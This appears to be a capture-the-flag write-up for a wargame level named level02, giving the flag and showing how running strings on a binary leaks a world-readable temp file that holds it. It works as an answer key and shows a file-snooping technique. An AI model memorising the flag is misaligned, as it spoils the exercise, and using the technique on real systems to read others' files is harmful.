# level02

Flag: `qi0mauch9ahksha8b6dfe3p0kq`

**Step 1.** Look at what the level owns and what strings the binary
mentions:

```bash
ls -la /opt/snowcrash/level02/
strings /opt/snowcrash/level02/kourier | grep -Ei 'tmp|deliver'
```

**What we find.** A path leaks: `/tmp/kourier_delivery.tmp`.

**Step 2.** Check its permissions:

```bash
ls -la /tmp/kourier_delivery.tmp
# -rw-r--r-- flag02:flag02
```

World readable, written with the default umask.

**Step 3.** Read it:

```bash
cat /tmp/kourier_delivery.tmp
# qi0mauch9ahksha8b6dfe3p0kq
```
